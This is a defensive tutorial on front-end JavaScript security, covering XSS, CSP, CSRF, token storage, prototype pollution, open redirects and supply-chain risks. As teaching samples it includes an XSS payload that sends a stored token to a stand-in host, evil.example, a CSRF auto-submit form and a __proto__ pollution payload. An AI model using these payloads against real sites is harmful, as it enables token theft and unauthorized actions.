# Security in JavaScript

The front-end attacks you are expected to know and the habits that stop them: XSS and safe DOM APIs, sanitising HTML, Content Security Policy, CSRF and cookies, token storage, dangerous dynamic code, prototype pollution, open redirects, clickjacking, third-party scripts, npm supply-chain risks and secrets.

## 1. The Threat Model in One Page

Everything that runs in the browser is visible to and changeable by the user. The browser is **not** a trusted environment: the server must always re-check permissions and validate input. Front-end security is about protecting **other users** (and the current user from third parties), not about hiding logic.

| Attack | What the attacker gets | Main defence |
| --- | --- | --- |
| XSS (cross-site scripting) | Runs their script in your origin: reads data, calls your API as the victim | Never treat data as HTML; CSP; sanitise |
| CSRF (cross-site request forgery) | Makes the victim's browser send an authenticated request | SameSite cookies, CSRF tokens, no cookie auth for state-changing GETs |
| Clickjacking | Tricks the user into clicking your page inside an invisible frame | `frame-ancestors` / `X-Frame-Options` |
| Open redirect | Uses your domain to bounce victims to a phishing site | Allow-list redirect targets |
| Prototype pollution | Changes behaviour of every object in the app | Validate keys, `Object.create(null)`, `Map` |
| Supply chain | Malicious code inside a dependency | Lockfiles, audits, few dependencies, SRI |

**Coming from C#:** Razor and Blazor HTML-encode output by default (`@patient.Name`), and you had to opt out with `Html.Raw`. In plain JavaScript the opt-out is everywhere: `innerHTML`, `insertAdjacentHTML`, `outerHTML` and `document.write` all parse strings as HTML. React behaves like Razor (escapes by default, `dangerouslySetInnerHTML` is the opt-out).

## 2. Cross-Site Scripting (XSS)

XSS happens when attacker-controlled text ends up being **executed** as HTML or JavaScript in your page. Once script runs in your origin, it can do anything your own code can: read the DOM, read `localStorage`, call `/api/claims/1002/approve` with the victim's cookies.

### Three types

| Type | Where the payload lives | Example |
| --- | --- | --- |
| **Stored** | Saved in the database, served to every viewer | Patient name field saved with a script; every claims officer who opens the list runs it |
| **Reflected** | In the request (URL/query), echoed back by the server | `/search?q=<script>...` rendered into the results page |
| **DOM-based** | Never reaches the server; client JS reads `location`, `hash`, `postMessage` and writes to a sink | `el.innerHTML = location.hash.slice(1)` |

### Patient-name payload example

A user submits a claim with this "patient name":

```js
const patient = `<img src=x onerror="fetch('https://evil.example/steal?c=' + encodeURIComponent(localStorage.token))">`;
```

The claims list then renders it the unsafe way:

```js
// VULNERABLE: string becomes HTML, the onerror handler runs for every viewer
row.innerHTML = `<td>${claim.id}</td><td>${claim.patient}</td>`;
```

`<script>` tags inserted via `innerHTML` do not execute, but event-handler attributes (`onerror`, `onload`), `javascript:` URLs and SVG payloads do, so "we strip `<script>`" is not a defence.

### Safe DOM APIs

```js
// SAFE: textContent never parses HTML
const td = document.createElement('td');
td.textContent = claim.patient;          // shows the literal text <img src=x ...>
row.append(td);

// SAFE: attributes via properties / setAttribute for non-URL, non-handler attributes
input.value = claim.patient;
row.dataset.id = String(claim.id);
```

| Sink | Parses HTML / runs code? | Use instead |
| --- | --- | --- |
| `el.innerHTML = s`, `outerHTML`, `insertAdjacentHTML` | Yes | `textContent`, `createElement` + `append` |
| `document.write(s)` | Yes | Never use |
| `el.setAttribute('onclick', s)` | Yes (handler) | `addEventListener` |
| `a.href = s` | `javascript:` URLs run | Validate the protocol (below) |
| `eval(s)`, `new Function(s)`, `setTimeout(s)` | Yes | Real functions |
| `el.textContent = s`, `input.value = s`, `new Text(s)` | No | Safe |

**Validating URLs** before using user data in `href` or `src`:

```js
function safeUrl(input) {
  try {
    const url = new URL(input, location.origin);
    return ['http:', 'https:', 'mailto:'].includes(url.protocol) ? url.href : '#';
  } catch {
    return '#';
  }
}
link.href = safeUrl(claim.documentUrl);   // "javascript:alert(1)" → "#"
```

**Escaping for templates** (when you must build HTML strings, e.g. a tiny render function):

```js
const escapeHtml = (s) =>
  String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]);

row.innerHTML = `<td>${claim.id}</td><td>${escapeHtml(claim.patient)}</td>`;
```

Escaping works for text content and quoted attribute values. It does **not** make a value safe inside `<script>`, inside an unquoted attribute, in a `style`, or in a URL; that is why structured DOM APIs are the default.

## 3. Sanitising with DOMPurify When HTML Is Needed

Sometimes you really need user HTML: a rich-text claim note with bold and lists. Escape-everything breaks that, so you **sanitise**: parse the HTML and keep only an allow-list of tags and attributes. Do not write your own sanitiser with regex; use DOMPurify (well-tested, maintained).

```bash
npm install dompurify
```

```js
import DOMPurify from 'dompurify';

const dirty = '<p>Approved <b>40,000</b><img src=x onerror=alert(1)></p>';
const clean = DOMPurify.sanitize(dirty, {
  ALLOWED_TAGS: ['p', 'b', 'i', 'em', 'strong', 'ul', 'ol', 'li', 'br'],
  ALLOWED_ATTR: [],
});
notes.innerHTML = clean;   // '<p>Approved <b>40,000</b></p>' (the img is removed)
```

**Rules**

- Sanitise as late as possible, right before inserting (data might be modified after an earlier check).
- Sanitise on the client even if the server sanitised too; HTML context matters.
- The **Trusted Types** API (Chromium; check browser support on caniuse / MDN) plus CSP `require-trusted-types-for 'script'` makes `innerHTML = string` throw unless the value came through an approved policy, which turns "remember to sanitise" into an enforced rule.
- The **Sanitizer API** (`el.setHTML(html)`) is being standardised and shipping; check browser support before relying on it, and keep DOMPurify as the portable option.

## 4. Content Security Policy (CSP)

CSP is an HTTP response header that tells the browser which sources of script, style, images and connections are allowed. It is a **second line of defence**: if an XSS bug slips through, the injected inline script is blocked.

```text
Content-Security-Policy:
  default-src 'self';
  script-src 'self';
  style-src 'self';
  img-src 'self' data:;
  connect-src 'self' https://localhost:7080;
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self'
```

(In the real header this is one line separated by semicolons.)

| Directive | Controls |
| --- | --- |
| `default-src` | Fallback for every fetch directive not listed |
| `script-src` | Where scripts may come from; whether inline/eval are allowed |
| `connect-src` | `fetch`, XHR, WebSocket targets |
| `img-src`, `style-src`, `font-src` | Their resource types |
| `object-src 'none'` | Blocks plugins (`<object>`, `<embed>`) |
| `base-uri 'none'` | Stops an injected `<base>` tag re-pointing relative URLs |
| `frame-ancestors` | Who may frame this page (clickjacking) |
| `report-to` / `report-uri` | Where violation reports are sent |

### Nonces (strict CSP)

A modern "strict CSP" uses a random nonce per response instead of host allow-lists:

```text
Content-Security-Policy: script-src 'nonce-r4nd0mBase64==' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

```html
<script nonce="r4nd0mBase64==" src="/js/app.js"></script>
<script nonce="r4nd0mBase64==">window.APP_CONFIG = { api: '/api' };</script>
```

- The server generates a **new unpredictable nonce for every response** and puts it in both the header and the allowed tags. An attacker who injects `<script>` cannot guess it.
- `'strict-dynamic'` lets scripts loaded by a trusted (nonce'd) script load further scripts, which makes bundlers and lazy chunks work.
- Hash-based CSP (`'sha256-...'`) is the alternative for static pages.

### Why `unsafe-inline` is a problem

```text
script-src 'self' 'unsafe-inline'    // allows ANY inline <script> and onclick="..." attributes
```

`'unsafe-inline'` re-enables exactly what XSS payloads use (inline scripts and event-handler attributes), so the CSP stops almost nothing. Likewise `'unsafe-eval'` allows `eval` and `new Function`. Move inline handlers to `addEventListener`, inline scripts to files or nonces.

**Rollout tip:** start with `Content-Security-Policy-Report-Only` to collect violations without breaking the site, fix them, then switch to the enforcing header.

**Coming from C#:** in ASP.NET Core you add the header in middleware (`context.Response.Headers.ContentSecurityPolicy = "..."`) and generate the nonce per request, passing it to Razor via `HttpContext.Items`.

## 5. CSRF and SameSite Cookies

CSRF abuses the fact that browsers attach cookies automatically. If the Claims API authenticates with a cookie, a malicious page can do:

```html
<!-- on evil.example -->
<form action="https://claims.example/api/claims/1002/approve" method="POST" id="f"></form>
<script>document.getElementById('f').submit();</script>
```

The victim's browser sends the request **with their session cookie**. The attacker cannot read the response, but the claim is approved.

**Defences**

| Defence | How |
| --- | --- |
| `SameSite=Lax` (browser default in Chromium when unspecified) | Cookie not sent on cross-site POST/fetch; still sent on top-level GET navigation |
| `SameSite=Strict` | Never sent cross-site (even when following a link in, so user appears logged out) |
| Anti-CSRF token | Server issues a random token; client echoes it in a header (`X-CSRF-TOKEN`); attacker cannot read it |
| Check `Origin` / `Sec-Fetch-Site` header | Reject state-changing requests from other sites |
| Never change state on GET | GET links are still sent with Lax cookies |
| Bearer tokens in `Authorization` header | Not attached automatically, so no CSRF (but XSS can steal them) |

```text
Set-Cookie: session=abc123; Path=/; Secure; HttpOnly; SameSite=Lax
```

```js
// Sending the CSRF token with fetch
const token = document.querySelector('meta[name="csrf-token"]').content;
await fetch('/api/claims/1002/approve', {
  method: 'POST',
  credentials: 'same-origin',
  headers: { 'X-CSRF-TOKEN': token },
});
```

**Coming from C#:** ASP.NET Core's antiforgery (`[ValidateAntiForgeryToken]`, `AddAntiforgery`) implements the token pattern; for SPAs configure it to read the token from a header.

CORS is **not** CSRF protection: CORS controls whether a page may *read* a cross-origin response; simple form POSTs are sent regardless.

## 6. Token Storage Trade-offs

Where should an SPA keep its access token?

| Storage | XSS can steal it? | CSRF risk? | Survives reload? | Notes |
| --- | --- | --- | --- | --- |
| In memory (a variable / closure) | Harder (script can still use it while page is open) | No | No: re-obtain via refresh | Pair with a refresh token in an httpOnly cookie |
| `localStorage` / `sessionStorage` | **Yes**, trivially (`localStorage.token`) | No | Yes / per tab | Simple but any XSS = token theft |
| `httpOnly` `Secure` `SameSite` cookie | No (JS cannot read it) | Yes, mitigate with SameSite + CSRF token | Yes | Often via a BFF (Backend-for-Frontend) |

**Practical guidance**

- The current common recommendation for browser apps is the **BFF pattern**: the server keeps tokens, the browser only has an httpOnly session cookie.
- If the SPA must hold tokens, keep the access token in memory, short-lived, and refresh via an httpOnly cookie.
- No storage choice survives XSS fully: an attacker running script can make API calls as the user. **Preventing XSS is the real fix.**

```js
// In-memory token holder (module scope = private)
let accessToken = null;
export const setToken = (t) => { accessToken = t; };
export const authFetch = (url, init = {}) =>
  fetch(url, { ...init, headers: { ...init.headers, Authorization: `Bearer ${accessToken}` } });
```

## 7. `eval`, `new Function` and `setTimeout(string)`

Anything that turns a string into code is an injection sink.

```js
// All of these execute strings as code
eval('approve(' + userInput + ')');
new Function('a', 'return a + ' + userInput);
setTimeout('refresh(' + id + ')', 1000);    // string form = eval
setInterval('tick()', 1000);
```

**Why it is bad:** code injection, blocks CSP (needs `'unsafe-eval'`), hurts performance (engine cannot optimise), and makes debugging harder.

**Safe alternatives**

```js
setTimeout(() => refresh(id), 1000);             // pass a function
const data = JSON.parse(text);                  // parse data, never eval it
const handlers = { approve, reject };           // look up, do not build code
handlers[action]?.(claim);                      // but validate `action` (see prototype pollution)
const field = 'amount';
claim[field];                                   // dynamic property access, no eval
```

## 8. Prototype Pollution

If attacker-controlled keys are copied into objects, a key of `__proto__` (or `constructor.prototype`) changes `Object.prototype`, so **every** object in the app inherits the attacker's property.

### The vulnerable merge

```js
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      if (!target[key]) target[key] = {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// JSON.parse creates an OWN property literally named "__proto__"
const payload = JSON.parse('{"__proto__": {"isAdmin": true}}');
merge({}, payload);

const user = {};
console.log(user.isAdmin);   // → true   (every object is now "admin")
```

Why it works: `target['__proto__']` returns `Object.prototype` (the getter), so the recursive call writes `isAdmin` onto `Object.prototype`.

### Fixes

```js
// 1. Block dangerous keys and only copy own properties
const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);
function safeMerge(target, source) {
  for (const key of Object.keys(source)) {            // own enumerable keys only
    if (BLOCKED.has(key)) continue;
    const value = source[key];
    if (value && typeof value === 'object' && !Array.isArray(value)) {
      if (!Object.hasOwn(target, key)) target[key] = {};   // ES2022
      safeMerge(target[key], value);
    } else {
      target[key] = value;
    }
  }
  return target;
}

// 2. Prototype-less objects for dictionaries of user keys
const lookup = Object.create(null);
lookup.__proto__ = 'x';               // just a normal key, no prototype to pollute
'toString' in lookup;                  // → false

// 3. Use Map for user-keyed data
const byPatient = new Map();
byPatient.set('__proto__', []);        // harmless

// 4. Check ownership, not inherited values
if (Object.hasOwn(options, 'isAdmin') && options.isAdmin) { /* ... */ }

// 5. Defence in depth: freeze the built-in prototypes at startup
Object.freeze(Object.prototype);
Object.freeze(Array.prototype);       // may break old libraries that patch prototypes: test first
```

Also: validate input against a schema (e.g. Zod, Ajv) so unexpected keys never reach merge logic; Node has a `--disable-proto=delete` flag that removes the `__proto__` accessor. See "Proxy, Reflect & Metaprogramming" and "Prototypes & Inheritance".

## 9. Open Redirects

```js
// VULNERABLE: /login?returnUrl=https://evil.example/fake-login
const returnUrl = new URLSearchParams(location.search).get('returnUrl');
location.href = returnUrl;
```

Users trust the real domain in the link, then land on a phishing page. Fix: only allow same-origin relative paths (or an allow-list).

```js
function safeReturnUrl(value) {
  try {
    const url = new URL(value, location.origin);
    return url.origin === location.origin ? url.pathname + url.search + url.hash : '/';
  } catch {
    return '/';
  }
}
location.href = safeReturnUrl(returnUrl);   // "//evil.example" resolves to another origin → "/"
```

Watch for tricks like `//evil.example` (protocol-relative) and `/\evil.example` (some browsers normalise backslashes); resolving through `new URL` and comparing `origin` handles both. **Coming from C#:** this is what `Url.IsLocalUrl` / `LocalRedirect()` do in ASP.NET Core.

## 10. Clickjacking

An attacker loads your claims page in a transparent `<iframe>` over a fake "Win a prize" button; the victim clicks "Approve" without knowing.

```text
Content-Security-Policy: frame-ancestors 'none'          // nobody may frame this page
Content-Security-Policy: frame-ancestors 'self'          // only same origin
X-Frame-Options: DENY                                     // older header, still widely sent
```

Set these as **HTTP headers**; `frame-ancestors` is ignored in a `<meta>` CSP tag. JavaScript "frame-busting" (`if (top !== self) top.location = self.location`) is unreliable and should not be the only defence.

## 11. Third-Party Scripts and Subresource Integrity

Every `<script src="https://cdn...">` runs with full access to your page. If the CDN or the vendor is compromised, so are you (this has happened with analytics and polyfill CDNs).

**Subresource Integrity (SRI)** pins the exact file content:

```html
<script
  src="https://cdn.jsdelivr.net/npm/dompurify@3.2.4/dist/purify.min.js"
  integrity="sha384-BASE64HASHOFTHEFILE..."
  crossorigin="anonymous"></script>
```

- If the file changes by one byte, the hash fails and the browser refuses to run it.
- Generate with `openssl dgst -sha384 -binary purify.min.js | openssl base64 -A` (or use the hash the CDN shows).
- Only works with **pinned versions**; `@latest` URLs would break.

**Other rules:** load as few third parties as possible, self-host where you can, sandbox untrusted widgets in `<iframe sandbox>`, restrict them with CSP, and remember a tag manager is a way for non-developers to add arbitrary scripts.

## 12. npm Supply-Chain Risks

A typical front-end project pulls in hundreds of transitive packages, any of which runs code at install time (`postinstall`) and at runtime.

| Risk | Example | Mitigation |
| --- | --- | --- |
| Known vulnerabilities | Old version of a parser with ReDoS | `npm audit`, Dependabot / Renovate |
| Typosquatting | `expres`, `lodahs`, `cross-env.js` | Copy names from official docs, check weekly downloads and repo |
| Compromised maintainer | Popular package publishes a malicious patch version | Lockfile, `npm ci`, review lockfile diffs, delay auto-upgrades |
| Install scripts | `postinstall` that steals env vars | `npm ci --ignore-scripts` in CI where possible; pnpm blocks build scripts by default |
| Dependency confusion | Public package with the same name as your private one | Scoped packages (`@company/`), registry config in `.npmrc` |

```bash
npm audit                     # list known vulnerabilities
npm audit fix                 # apply compatible fixes
npm ci                        # install exactly what package-lock.json says
npm ls some-package           # who depends on it?
npm view some-package         # check maintainers, versions, repository
```

**Commit `package-lock.json`** and use `npm ci` in CI so builds are reproducible. More in "Tooling: npm, Bundlers & Linting".

## 13. Secrets in Front-End Code: Never

Anything shipped to the browser can be read: bundles, source maps, environment variables baked in at build time, network requests.

```js
// WRONG: visible to anyone with DevTools
const PAYMENT_API_KEY = 'sk_live_...';
const dbPassword = import.meta.env.VITE_DB_PASSWORD;   // Vite inlines VITE_* vars into the bundle
```

- Build tools inline public env vars (`VITE_*`, `NEXT_PUBLIC_*`) into JS. Only put **public** values there (API base URL, a publishable key).
- Secret calls go through your server (the Claims API), which holds the secret and applies authorisation.
- Minification is not protection; obfuscation is not protection.
- Be careful with production source maps: they expose original source (fine if there are no secrets, but decide deliberately).

## 14. Security Checklist

| Area | Do | Avoid |
| --- | --- | --- |
| Rendering data | `textContent`, `createElement`, framework escaping | `innerHTML` with untrusted data |
| User HTML | DOMPurify with an allow-list | Regex "sanitisers" |
| URLs from users | `new URL` + protocol/origin allow-list | Raw `href = input`, raw redirects |
| Dynamic code | Functions, lookup tables, `JSON.parse` | `eval`, `new Function`, string `setTimeout` |
| Objects from input | Schema validation, `Map`, `Object.create(null)`, `Object.hasOwn` | Recursive merge of raw JSON |
| Headers | CSP with nonces, `frame-ancestors`, HSTS, `X-Content-Type-Options: nosniff` | `unsafe-inline`, `unsafe-eval` |
| Cookies | `Secure; HttpOnly; SameSite=Lax/Strict` | Session cookies readable by JS |
| State-changing requests | POST/PUT/DELETE + CSRF token or bearer header | Side effects on GET |
| Tokens | Memory or httpOnly cookie (BFF) | Long-lived tokens in `localStorage` |
| Third parties | SRI, pinned versions, CSP | Unpinned CDN scripts |
| Dependencies | Lockfile, `npm ci`, `npm audit`, few deps | Random packages for one-liners |
| Secrets | Server side only | API keys in bundles or env vars baked into the client |
| Authorisation | Always enforced on the server | Hiding buttons as "security" |

## 15. Practice

**1. Render a claims table row safely** (no `innerHTML`).

```js
function renderRow(claim) {
  const tr = document.createElement('tr');
  for (const value of [claim.id, claim.patient, claim.hospital, claim.status]) {
    const td = document.createElement('td');
    td.textContent = String(value);
    tr.append(td);
  }
  return tr;
}
tbody.append(...claims.map(renderRow));
```

**2. Write `isSafeHttpUrl(value)`** that allows only absolute http/https URLs.

```js
function isSafeHttpUrl(value) {
  try {
    const { protocol } = new URL(value);
    return protocol === 'http:' || protocol === 'https:';
  } catch {
    return false;
  }
}
isSafeHttpUrl('https://localhost:7080/api/claims');   // → true
isSafeHttpUrl('javascript:alert(1)');                 // → false
isSafeHttpUrl('/relative');                           // → false (no base)
```

**3. Fix this pollution-prone counter.**

```js
// Vulnerable: counts[name] where name could be "__proto__"
const counts = {};
for (const c of claims) counts[c.patient] = (counts[c.patient] ?? 0) + 1;
```

```js
const counts = new Map();
for (const c of claims) counts.set(c.patient, (counts.get(c.patient) ?? 0) + 1);
// or: const counts = Object.groupBy(claims, c => c.patient) (ES2024; returns a null-prototype object)
```

**4. Replace the string timer.**

```js
setTimeout('reload(' + claimId + ')', 500);   // before
setTimeout(() => reload(claimId), 500);       // after
```

**5. Write a CSP header** for a SPA served from the same origin that calls `https://localhost:7080`, loads no third-party scripts, and must not be framed.

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; connect-src 'self' https://localhost:7080; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
```

## 16. Important Points, Cheat Sheet, Checklist and Interview Questions

**Important points**

- The browser is untrusted; authorisation and validation always happen on the server.
- XSS is the big one: stored, reflected and DOM-based all end with untrusted data reaching an HTML or code sink.
- `textContent` and DOM construction are safe; `innerHTML` with user data is not. Stripping `<script>` is not enough.
- If you need user HTML, sanitise with DOMPurify immediately before insertion.
- CSP is defence in depth; a nonce-based strict CSP without `unsafe-inline` blocks most injected script.
- CSRF exists because cookies are sent automatically; use SameSite cookies plus CSRF tokens, and never change state on GET.
- No token storage is XSS-proof; prefer httpOnly cookies (BFF) or in-memory short-lived tokens over `localStorage`.
- `eval`, `new Function` and string timers are code-injection sinks.
- Prototype pollution comes from copying untrusted keys like `__proto__`; use `Map`, `Object.create(null)`, `Object.hasOwn` and key filters.
- Pin and verify third-party scripts with SRI; lock and audit npm dependencies.
- Nothing in the bundle is secret.

**Cheat sheet**

```js
el.textContent = userText;                                  // safe text
el.innerHTML = DOMPurify.sanitize(userHtml);                // only when HTML is required
const ok = ['http:', 'https:'].includes(new URL(u, location.origin).protocol);   // URL check
const local = new URL(r, location.origin).origin === location.origin;           // redirect check
setTimeout(() => run(id), 100);                             // never setTimeout('run()')
const dict = Object.create(null);                           // no prototype to pollute
if (Object.hasOwn(obj, key)) { /* own property only */ }    // ES2022
const byKey = new Map();                                     // user-keyed data
// Headers (server):
// Content-Security-Policy: script-src 'nonce-RANDOM' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
// Set-Cookie: session=...; Secure; HttpOnly; SameSite=Lax
// <script src="..." integrity="sha384-..." crossorigin="anonymous"></script>
// npm ci && npm audit
```

**Checklist**

- [ ] Explain stored, reflected and DOM-based XSS with an example of each
- [ ] Render user data with `textContent` and DOM APIs instead of `innerHTML`
- [ ] Sanitise rich text with DOMPurify and an allow-list
- [ ] Write a CSP with nonces and explain why `unsafe-inline` defeats it
- [ ] Explain CSRF, SameSite values and the CSRF token pattern
- [ ] Compare memory, `localStorage` and httpOnly cookie token storage
- [ ] Reproduce and fix a prototype pollution bug in a merge function
- [ ] Validate redirect targets and user-supplied URLs with `new URL`
- [ ] Add SRI to a CDN script and explain lockfiles, `npm ci` and `npm audit`

**Interview questions (short answers)**

1. **What is XSS?** Injecting attacker-controlled script into a page so it runs in the site's origin with the victim's privileges.
2. **Stored vs reflected vs DOM-based XSS?** Stored is saved on the server and served to others; reflected is echoed from the request; DOM-based happens entirely in client JS reading from sources like `location` into sinks like `innerHTML`.
3. **Why is `textContent` safe and `innerHTML` not?** `textContent` sets plain text; `innerHTML` parses the string as HTML, including event-handler attributes.
4. **Does removing `<script>` tags prevent XSS?** No; payloads use `onerror`, `onload`, `javascript:` URLs, SVG and more.
5. **What is CSP?** A response header that restricts where scripts and other resources may load from and blocks inline script unless allowed by nonce or hash.
6. **Why use nonces in CSP?** Only scripts carrying the per-response random nonce run, so injected scripts are blocked without maintaining host lists.
7. **What is CSRF and how do SameSite cookies help?** A cross-site page makes the victim's browser send an authenticated request; `SameSite=Lax/Strict` stops the cookie being sent on cross-site subrequests.
8. **Is CORS a CSRF defence?** No; CORS controls reading responses, not whether simple requests are sent.
9. **Where should an SPA store tokens?** Ideally not in JS at all (httpOnly cookie via a BFF); otherwise in memory with short expiry. `localStorage` is readable by any XSS.
10. **What is prototype pollution?** Writing attacker-controlled properties onto `Object.prototype` (via keys like `__proto__`), affecting every object.
11. **How do you prevent prototype pollution?** Filter `__proto__`/`constructor`/`prototype`, copy only own keys, use `Map` or `Object.create(null)`, validate with a schema, optionally freeze prototypes.
12. **What is an open redirect?** A redirect that uses an unvalidated URL parameter, letting attackers send users from your domain to a malicious site.
13. **How do you prevent clickjacking?** `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`) and `X-Frame-Options: DENY`.
14. **What is Subresource Integrity?** An `integrity` hash on `<script>`/`<link>` so the browser refuses a file whose content changed.
15. **Can you hide an API key in front-end code?** No; anything in the bundle or network traffic is public. Keep secrets on the server.
